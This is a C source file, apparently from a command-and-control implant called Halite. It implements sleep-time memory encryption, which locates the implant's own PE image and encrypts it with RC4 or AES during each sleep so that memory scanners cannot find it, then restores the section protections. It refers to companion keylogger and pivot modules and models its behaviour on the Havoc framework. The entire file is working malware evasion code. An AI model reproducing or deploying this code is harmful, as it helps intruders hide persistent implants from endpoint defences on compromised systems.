/* Sleep-time memory encryption - see sleep_mask.h.
 *
 * One engine function (mask_engine) does the whole masked wait: it is
 * the ONLY image code running while the image is encrypted besides
 * the cipher module's own pass (the rc4 path runs an external cipher
 * over the whole image and needs no in-image code in the window). The
 * exclusion hole covers the engine and, for the in-image cipher modes,
 * sleep_cipher.c's in-window code. The engine resolves every API
 * pointer it needs BEFORE the window opens (the api table lives in the
 * image) and calls externals through those cached pointers while it is
 * closed.
 *
 * Everything the window touches that belongs to the beacon - the cipher
 * context (key, sbox, schedule), the USTRING descriptors, the
 * protection scratch - lives on the stack, outside the image.
 */

#include "sleep_mask.h"

#include "keylog.h"
#include "pic_api.h"
#include "pivot.h"
#include "sleep_cipher.h"
#include "util.h"

#include <stdint.h>
#include <string.h>

#define PAGE_SIZE 0x1000u

/* ------------------------------------------------------------------ */
/* image discovery                                                     */
/* ------------------------------------------------------------------ */

static uint16_t rd16(const uint8_t *p)
{
    return (uint16_t)(p[0] | ((uint16_t)p[1] << 8));
}

static uint32_t rd32(const uint8_t *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) |
           ((uint32_t)p[3] << 24);
}

/* SizeOfImage from a validated PE headers pointer ('PE\0\0' already
 * checked); 0 when the optional-header magic is unknown. The offset
 * differs between PE32 (0x34) and PE32+ (0x38) - the 8-byte ImageBase
 * in the 64-bit optional header shifts everything after it. */
static uint32_t nt_size_of_image(const uint8_t *nt)
{
    const uint8_t *opt = nt + 24; /* past signature + FILE_HEADER */
    uint16_t magic = rd16(opt);
    if (magic == 0x20b) {
        return rd32(opt + 0x38); /* PE32+ */
    }
    if (magic == 0x10b) {
        return rd32(opt + 0x34); /* PE32 */
    }
    return 0;
}

/* Locates the running image. Exe build: the module handle IS the image.
 * PIC build: the blob was mapped page-aligned with its headers (the
 * manual-map contract - see tools/blobtest.c), so scan backwards from a
 * static anchor for the MZ/PE signature; a bounded walk, cheap when it
 * misses (the beacon sleeps between attempts anyway). */
int sleep_image_locate(uint8_t **base_out, size_t *size_out)
{
#ifdef HALITE_PIC
    const uint8_t *anchor = (const uint8_t *)(void *)sleep_image_locate;
    uintptr_t cand = ((uintptr_t)anchor) & ~(uintptr_t)(PAGE_SIZE - 1);
    for (int i = 0; i < 4096; i++, cand -= PAGE_SIZE) {
        if (rd16((const uint8_t *)cand) != 0x5A4D) {
            continue; /* 'MZ' */
        }
        uint32_t e_lfanew = rd32((const uint8_t *)cand + 0x3c);
        if (e_lfanew == 0 || e_lfanew > 0x10000) {
            continue;
        }
        const uint8_t *nt = (const uint8_t *)cand + e_lfanew;
        if (rd32(nt) != 0x00004550u) {
            continue; /* 'PE\0\0' */
        }
        uint32_t size = nt_size_of_image(nt);
        if (size < PAGE_SIZE || size > 64u * 1024u * 1024u) {
            continue;
        }
        /* The anchor must sit inside the candidate image. */
        if ((uintptr_t)anchor < cand ||
            (uintptr_t)anchor >= cand + size) {
            continue;
        }
        *base_out = (uint8_t *)cand;
        *size_out = size;
        return 1;
    }
    return 0;
#else
    HMODULE self = api.GetModuleHandleA(NULL);
    if (!self) {
        return 0;
    }
    const uint8_t *base = (const uint8_t *)(void *)self;
    uint32_t e_lfanew = rd32(base + 0x3c);
    if (e_lfanew == 0 || e_lfanew > 0x10000) {
        return 0;
    }
    const uint8_t *nt = base + e_lfanew;
    if (rd32(nt) != 0x00004550u) {
        return 0;
    }
    uint32_t size = nt_size_of_image(nt);
    if (size < PAGE_SIZE || size > 64u * 1024u * 1024u) {
        return 0;
    }
    *base_out = (uint8_t *)base;
    *size_out = size;
    return 1;
#endif
}

/* ------------------------------------------------------------------ */
/* section protection plan                                             */
/* ------------------------------------------------------------------ */

/* Section Characteristics -> page protection. Executable sections keep
 * their read/write bits; data sections never come back executable. */
static DWORD section_protection(uint32_t characteristics)
{
    const uint32_t mem_execute = 0x20000000u; /* IMAGE_SCN_MEM_EXECUTE */
    const uint32_t mem_read    = 0x40000000u; /* IMAGE_SCN_MEM_READ */
    const uint32_t mem_write   = 0x80000000u; /* IMAGE_SCN_MEM_WRITE */

    if (characteristics & mem_execute) {
        return (characteristics & mem_write) ? PAGE_EXECUTE_READWRITE
                                             : PAGE_EXECUTE_READ;
    }
    if (characteristics & mem_write) {
        return PAGE_READWRITE;
    }
    if (characteristics & mem_read) {
        return PAGE_READONLY;
    }
    return PAGE_EXECUTE;
}

int sleep_section_plan(uint8_t *base, sleep_section_restore *out, int max)
{
    uint32_t e_lfanew = rd32(base + 0x3c);
    if (e_lfanew == 0 || e_lfanew > 0x10000) {
        return 0;
    }
    const uint8_t *nt = base + e_lfanew;
    if (rd32(nt) != 0x00004550u) {
        return 0;
    }
    uint16_t nsec = rd16(nt + 6);
    uint16_t optsize = rd16(nt + 20);
    const uint8_t *secs = nt + 24 + optsize; /* section table */
    int n = 0;
    for (int i = 0; i < nsec && n < max; i++) {
        const uint8_t *s = secs + (size_t)i * 40;
        uint32_t vsize = rd32(s + 8);
        uint32_t vaddr = rd32(s + 12);
        uint32_t rawsize = rd32(s + 16);
        uint32_t chars = rd32(s + 36);
        uint32_t span = vsize ? vsize : rawsize;
        if (span == 0) {
            continue;
        }
        out[n].addr    = (uintptr_t)base + vaddr;
        out[n].size    = span;
        out[n].protect = section_protection(chars);
        n++;
    }
    return n;
}

/* ------------------------------------------------------------------ */
/* the engine                                                          */
/* ------------------------------------------------------------------ */

/* Background threads that run IMAGE code while the beacon sleeps: the
 * pivot listener's reader/accept threads and a running keylog session's
 * hook/poll thread. Havoc skips obfuscation whenever other threads are
 * up (Instance->Threads > 0); same gate here. */
int sleep_mask_busy(void)
{
    keylog_state kl;
    memset(&kl, 0, sizeof(kl));
    return pivot_active(NULL) || keylog_state_get(&kl);
}

/* noinline is load-bearing: the exclusion bounds below are derived from
 * this function's address, and an inlined/duplicated copy running from
 * somewhere else would mask its own code mid-loop. */
static __attribute__((noinline)) void
mask_engine(int mode, int tech, DWORD ms, uint8_t *base, size_t size)
{
    /* ---- plaintext phase: resolve + prepare (image still readable) -- */

    /* The api table is INSIDE the image - every pointer the window needs
     * is cached here, before the mask goes up. Types mirror the table
     * fields exactly (stdcall on 32-bit). */
    void   (WINAPI *w_sleep)(DWORD)                          = api.Sleep;
    pfn_NtDelayExecution   w_ntdelay                         = api.NtDelayExecution;
    pfn_RtlGenSystemSleep  w_sys                             = api.RtlGenSystemSleep;
    BOOL   (WINAPI *w_vprot)(LPVOID, SIZE_T, DWORD, PDWORD)  = api.VirtualProtect;
    pfn_SystemFunction032  w_sys032                          = api.SystemFunction032;

    LARGE_INTEGER li;
    li.QuadPart = -(LONGLONG)ms * 10000; /* 100 ns units -> ms */

    /* Cipher context: fresh random key for THIS sleep (+ the AES
     * sbox/key-schedule setup). Stack-resident - outside the image -
     * and holding everything the in-window pass reads from the beacon
     * side. */
    sleep_cipher_ctx cipher;
    sleep_cipher_init(&cipher, mode);

    uint8_t *img_end = base + size;

    /* rc4 path: the external cipher runs over two ranges straddling a
     * hole around the engine (an empty range is a harmless no-op
     * call). No image code runs in that window, so the hole only has
     * to cover the engine itself. */
    sleep_ustring rng_a, rng_b, key_us;
    if (mode == SLEEP_MASK_RC4) {
        uintptr_t eng     = (uintptr_t)(void *)mask_engine;
        uintptr_t excl_lo = (eng - 2 * PAGE_SIZE) & ~(uintptr_t)(PAGE_SIZE - 1);
        uintptr_t excl_hi = (eng + 3 * PAGE_SIZE - 1) & ~(uintptr_t)(PAGE_SIZE - 1);
        if (excl_lo < (uintptr_t)base) {
            excl_lo = (uintptr_t)base;
        }
        if (excl_hi > (uintptr_t)img_end) {
            excl_hi = (uintptr_t)img_end;
        }
        rng_a.Length = rng_a.MaximumLength = (DWORD)(excl_lo - (uintptr_t)base);
        rng_a.Buffer = base;
        rng_b.Length = rng_b.MaximumLength = (DWORD)((uintptr_t)img_end - excl_hi);
        rng_b.Buffer = (uint8_t *)excl_hi;
        key_us.Length = key_us.MaximumLength = 16; /* rc4 key: first 16 bytes */
        key_us.Buffer = cipher.key;
    } else {
        /* In-image cipher modes: the pass runs WHILE the image is
         * encrypted, so the hole must cover the engine AND the cipher
         * module's own in-window code (pass + block functions). */
        sleep_cipher_exclusion((uintptr_t)(void *)mask_engine, base, size,
                               &cipher.hole_lo, &cipher.hole_hi);
    }

    /* ---- window open: make the whole image writable ---------------- */
    DWORD dummy = 0;
    w_vprot(base, size, PAGE_EXECUTE_READWRITE, &dummy);

    /* ---- mask ------------------------------------------------------ */
    if (mode == SLEEP_MASK_RC4) {
        w_sys032(&rng_a, &key_us); /* symmetric: encrypt == decrypt */
        w_sys032(&rng_b, &key_us);
    } else {
        mask_cipher_pass(&cipher, base, size);
    }

    /* ---- the wait itself (external code only; image is encrypted) --- */
    if (tech == SLEEP_MASK_TECH_NT && w_ntdelay) {
        w_ntdelay(FALSE, &li);
    } else if (tech == SLEEP_MASK_TECH_SYS && w_sys) {
        w_sys(FALSE, ms);
    } else {
        w_sleep(ms);
    }

    /* ---- unmask (symmetric: the same calls invert the mask) --------- */
    if (mode == SLEEP_MASK_RC4) {
        w_sys032(&rng_a, &key_us);
        w_sys032(&rng_b, &key_us);
    } else {
        mask_cipher_pass(&cipher, base, size);
    }
    memset(&cipher, 0, sizeof(cipher)); /* scrub key + schedule */

    /* ---- window closed: restore per-section protections ------------- */
    /* The image is plaintext again, so the section table and the api
     * table are readable once more. */
    sleep_section_restore secs[32];
    int n = sleep_section_plan(base, secs, 32);
    for (int i = 0; i < n; i++) {
        w_vprot((LPVOID)secs[i].addr, secs[i].size, secs[i].protect,
                &dummy);
    }
}

/* ------------------------------------------------------------------ */
/* public entry                                                        */
/* ------------------------------------------------------------------ */

int sleep_mask_wait(int mode, int tech, DWORD ms)
{
    if (mode == SLEEP_MASK_NONE) {
        return 0;
    }
    if (!api.VirtualProtect || !api.Sleep) {
        return 0;
    }
    if (mode == SLEEP_MASK_RC4 && !api.SystemFunction032) {
        return 0;
    }
    if (sleep_mask_busy()) {
        return 0; /* background threads may run image code */
    }
    uint8_t *base = NULL;
    size_t size = 0;
    if (!sleep_image_locate(&base, &size)) {
        return 0;
    }
    /* Manual-testing aid: the image base, printed right before the mask
     * window opens (debug builds only; %u because locate() bounds the
     * size to <64 MB, which keeps the print correct on x86 varargs too). */
    debug_log("sleep obf: implant image %p size %u", (void *)base,
              (unsigned)size);
    mask_engine(mode, tech, ms, base, size);
    return 1;
}
